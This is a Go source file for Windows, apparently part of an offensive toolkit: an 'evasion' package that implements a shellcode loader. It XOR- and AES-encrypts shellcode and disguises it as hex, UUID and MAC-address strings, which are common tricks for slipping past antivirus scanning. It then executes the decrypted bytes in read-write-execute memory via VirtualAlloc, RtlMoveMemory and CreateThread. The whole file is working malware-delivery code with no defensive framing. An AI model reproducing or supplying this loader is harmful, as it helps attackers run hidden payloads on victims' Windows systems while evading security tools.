//go:build windows

package evasion

import (
	"crypto/aes"
	"crypto/cipher"
	"crypto/rand"
	"encoding/hex"
	"fmt"
	"io"
	"runtime"
	"unsafe"

	"golang.org/x/sys/windows"
)

type ShellcodeLoader struct {
	Encryption string
	Key        []byte
	Shellcode  []byte
}

func (sl *ShellcodeLoader) XOREncode(key byte) ([]byte, error) {
	encoded := make([]byte, len(sl.Shellcode))
	for i := range sl.Shellcode {
		encoded[i] = sl.Shellcode[i] ^ key
	}
	return encoded, nil
}

func (sl *ShellcodeLoader) XORDecode(data []byte, key byte) ([]byte, error) {
	decoded := make([]byte, len(data))
	for i := range data {
		decoded[i] = data[i] ^ key
	}
	return decoded, nil
}

func (sl *ShellcodeLoader) AESEncrypt() ([]byte, error) {
	block, err := aes.NewCipher(sl.Key)
	if err != nil {
		return nil, err
	}

	plaintext := sl.Shellcode
	if len(plaintext)%aes.BlockSize != 0 {
		padding := aes.BlockSize - len(plaintext)%aes.BlockSize
		padded := make([]byte, len(plaintext)+padding)
		copy(padded, plaintext)
		for i := len(plaintext); i < len(padded); i++ {
			padded[i] = byte(padding)
		}
		plaintext = padded
	}

	ciphertext := make([]byte, aes.BlockSize+len(plaintext))
	iv := ciphertext[:aes.BlockSize]
	if _, err := io.ReadFull(rand.Reader, iv); err != nil {
		return nil, err
	}

	mode := cipher.NewCBCEncrypter(block, iv)
	mode.CryptBlocks(ciphertext[aes.BlockSize:], plaintext)

	return ciphertext, nil
}

func (sl *ShellcodeLoader) AESDecrypt(data []byte) ([]byte, error) {
	block, err := aes.NewCipher(sl.Key)
	if err != nil {
		return nil, err
	}

	if len(data) < aes.BlockSize {
		return nil, fmt.Errorf("ciphertext too short")
	}

	iv := data[:aes.BlockSize]
	ciphertext := data[aes.BlockSize:]

	if len(ciphertext)%aes.BlockSize != 0 {
		return nil, fmt.Errorf("ciphertext not multiple of block size")
	}

	plaintext := make([]byte, len(ciphertext))
	mode := cipher.NewCBCDecrypter(block, iv)
	mode.CryptBlocks(plaintext, ciphertext)

	padding := int(plaintext[len(plaintext)-1])
	if padding > aes.BlockSize || padding == 0 {
		return plaintext, nil
	}

	return plaintext[:len(plaintext)-padding], nil
}

func GenerateRandomKey(size int) []byte {
	key := make([]byte, size)
	rand.Read(key)
	return key
}

func EncodeShellcodeHex(shellcode []byte) string {
	return hex.EncodeToString(shellcode)
}

func DecodeShellcodeHex(encoded string) ([]byte, error) {
	return hex.DecodeString(encoded)
}

func ShellcodeToUUIDArray(shellcode []byte) []string {
	var uuids []string
	for i := 0; i+16 <= len(shellcode); i += 16 {
		chunk := shellcode[i : i+16]
		uuid := fmt.Sprintf("%08X-%04X-%04X-%04X-%012X",
			chunk[0:4], chunk[4:6], chunk[6:8], chunk[8:10], chunk[10:16])
		uuids = append(uuids, uuid)
	}
	return uuids
}

func ShellcodeToMACArray(shellcode []byte) []string {
	var macs []string
	for i := 0; i+6 <= len(shellcode); i += 6 {
		mac := fmt.Sprintf("%02X-%02X-%02X-%02X-%02X-%02X",
			shellcode[i], shellcode[i+1], shellcode[i+2],
			shellcode[i+3], shellcode[i+4], shellcode[i+5])
		macs = append(macs, mac)
	}
	return macs
}

func DecryptShellcode(encrypted []byte, key []byte) ([]byte, error) {
	if len(key) == 1 {
		decoded := make([]byte, len(encrypted))
		for i := range encrypted {
			decoded[i] = encrypted[i] ^ key[0]
		}
		return decoded, nil
	}

	sl := &ShellcodeLoader{Key: key}
	return sl.AESDecrypt(encrypted)
}

func ExecuteShellcode(shellcode []byte) error {
	if runtime.GOOS != "windows" {
		return fmt.Errorf("shellcode execution only supported on Windows")
	}

	addr, err := windows.VirtualAlloc(0, uintptr(len(shellcode)), windows.MEM_COMMIT|windows.MEM_RESERVE, windows.PAGE_EXECUTE_READWRITE)
	if err != nil {
		return fmt.Errorf("VirtualAlloc failed: %v", err)
	}

	kernel32 := windows.NewLazySystemDLL("kernel32.dll")
	rtlMoveMemory := kernel32.NewProc("RtlMoveMemory")
	createThread := kernel32.NewProc("CreateThread")

	rtlMoveMemory.Call(addr, uintptr(unsafe.Pointer(&shellcode[0])), uintptr(len(shellcode)))

	var threadID uint32
	thread, _, _ := createThread.Call(0, 0, addr, 0, 0, uintptr(unsafe.Pointer(&threadID)))
	if thread == 0 {
		windows.VirtualFree(addr, 0, windows.MEM_RELEASE)
		return fmt.Errorf("CreateThread failed")
	}

	windows.WaitForSingleObject(windows.Handle(thread), windows.INFINITE)
	windows.CloseHandle(windows.Handle(thread))
	return nil
}


